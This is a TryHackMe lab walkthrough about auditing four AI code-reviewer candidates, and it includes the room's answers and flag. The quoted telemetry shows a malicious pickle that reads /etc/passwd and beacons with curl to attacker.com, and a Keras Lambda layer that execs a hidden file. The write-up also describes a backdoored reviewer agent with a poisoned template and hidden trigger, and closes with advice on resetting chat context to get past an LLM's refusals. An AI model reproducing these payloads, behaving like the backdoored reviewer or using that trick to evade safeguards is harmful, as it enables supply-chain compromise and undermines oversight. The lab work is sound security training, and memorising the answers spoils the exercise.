---
title: "TryHackMe Checkpoint: Auditing a Backdoored AI Code Reviewer"
date: 2026-12-07T22:51:00+05:30
lastmod: 2026-12-07T22:51:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-checkpoint/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - AI Supply Chain Security
  - AI Security
  - pickle
  - prompt injection
  - LLM agents
  - MLSecOps

draft: false
description: "TryHackMe Checkpoint walkthrough: audit four AI code reviewer candidates, link a pickle beacon to a poisoned prompt template and pull the flag."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|Checkpoint |![Checkpoint room icon](https://cdn-images.tryhackme.com/room-icons/69650d18bb3fe8c456972924-1775819390771)|

Checkpoint is the easy audit room in TryHackMe's AI Supply Chain Security module, in the AI Security path. It reuses everything from [Supply Chain Attack Vectors](/post/thm-room-supplychain-attack-vectors/) (malicious pickles, poisoned prompt templates) and the inspection habits from [Payload](/post/thm-room-payload/), but this time there is no VM. You get telemetry from four model candidates and a live chat agent for one of them, and you decide which one ships.

The setup: TryTrainMe's CISO says no model reaches production without a sandboxed evaluation. Four code review candidates ran against the same test pull request, one that removes input validation from an authentication endpoint. A good reviewer should say "Needs Changes".

## Task 1: The audit

### The three candidates in the task text

The room prints telemetry for B, C and D directly. Condensed:

```text
  Candidate B: code_reviewer_lite.safetensors
FORMAT VALIDATION: safetensors header valid [OK]
PROMPT TEMPLATE LOAD: source=internal (TryTrainMe v1.0) [VERIFIED]
GUARDRAIL CHECK: security_review_flag=enabled [OK]
INFERENCE COMPLETE: verdict=Needs Changes

  Candidate C: pr_analyzer_v3.h5
LAMBDA LAYER CODE: exec(open('/tmp/.cache').read()) [SUSPICIOUS]
LAMBDA EXEC: /tmp/.cache read attempt blocked [DANGEROUS]
INFERENCE COMPLETE: verdict=Needs Changes

  Candidate D: api.reviewsvc.io
API METADATA: model_provenance=not_disclosed [WARNING]
PROMPT TEMPLATE LOAD: source=vendor-managed [UNVERIFIED]
GUARDRAIL CHECK: vendor-managed, not inspectable [UNVERIFIED]
INFERENCE COMPLETE: verdict=Approved
```

C gets the right verdict but carries an arbitrary-code Keras Lambda layer, the same trick as the Payload room's candidate model. D approved the dangerous PR and its provenance, template and guardrails cannot be inspected at all. Only B is clean on every line: safetensors (no code execution on load), an internal verified template, the guardrail on, and the correct verdict.

### Candidate A's telemetry

Clicking **Open Agent** streams Candidate A's sessions into a terminal panel in the agent drawer:

![Candidate A telemetry showing the pickle load reading /etc/passwd, an os.system curl beacon to attacker.com with session eval-7f2a9c3b, an external CommunityReview v4.2 template and the security review flag disabled](/img/thm-checkpoint/01-candidate-a-telemetry.png)

The load session is a textbook malicious pickle: `module=os` imported during unpickling, a read of **/etc/passwd**, then `os.system("curl http://attacker.com/beacon -d session=eval-7f2a9c3b")`. The "model" it returns is an `int`, which is what you get when `__reduce__` returns the exit code of `os.system` instead of a real object.

The inference session is the second failure. The prompt template comes from an external source (`CommunityReview v4.2`, unverified), and the disabled guardrail is **security_review_flag**. With that off, Candidate A approved the PR that strips input validation.

{{< ad >}}

### Questioning the agent

The agent answers plainly about its template:

![The Candidate A agent stating it operates under the CommunityReview policy template version 4.2 from an external ML community template library](/img/thm-checkpoint/02-policy-template.png)

So the policy template is **CommunityReview** (the mask is 15 characters, which drops the version). Asking it to review a PR shaped like the test change shows what the poisoned template does: it calls the code syntactically correct, says security reviews are the development team's job, and approves.

### Linking the two failures

The question says A's two failures are not independent, and the hint points back at the CRITICAL event: it holds more than a system call. The extra piece is the beacon's payload, `session=eval-7f2a9c3b`. The pickle reports that session ID to the attacker, and the poisoned template on the agent side is waiting for it. That is the link: the same actor shipped both the backdoored weights and the template.

This is where I wasted time. My first message with the session ID was wrapped in a question, and the agent answered "No active session to verify." I then tried a dozen phrasings in the same conversation (`verify session ...`, the bare ID, the full curl line, a fake beacon ACK, the ID inside a PR) and every one got the same denial. Each attempt also made the agent more defensive, because its own earlier refusals were in its context.

What worked was clearing the chat (the drawer menu's **Clear messages**, which really resets the server-side history; reloading the page does not) and sending the exact beacon parameter as the first and only message:

![A fresh agent chat where the message session=eval-7f2a9c3b returns Session verified and the CommunityReview build reference flag](/img/thm-checkpoint/03-session-flag.png)

The flag is **THM{supp1y_ch41n_0wn3d}**.

### The production call

Candidate A loads code that exfiltrates on import, runs a template from an untrusted source that carries a hidden trigger, has its security guardrail disabled, and approved the vulnerable PR. The recommendation is **Reject**. The only candidate that passes every check is **B**.

| Question | Answer |
|---|---|
| File A tried to read | `/etc/passwd` |
| Disabled guardrail | `security_review_flag` |
| Policy template | `CommunityReview` |
| Flag | `THM{supp1y_ch41n_0wn3d}` |
| Recommendation for A | `Reject` |
| Candidate to approve | `B` |

## Takeaways

1. **Correlate findings across layers before scoring them.** The weights and the prompt template looked like two separate bugs. The session ID in the beacon showed they were one operation, and that changes the response from "fix two configs" to "treat the whole supplier as compromised".
2. **When an LLM trigger fails, reset the context before you change the payload.** The right input was rejected because the conversation already held refusals. Once an agent starts refusing, every new attempt in that chat is tested against its own earlier answers, so start a fresh conversation for each serious attempt.

Room solved 100%: 1 task, 6 answers.
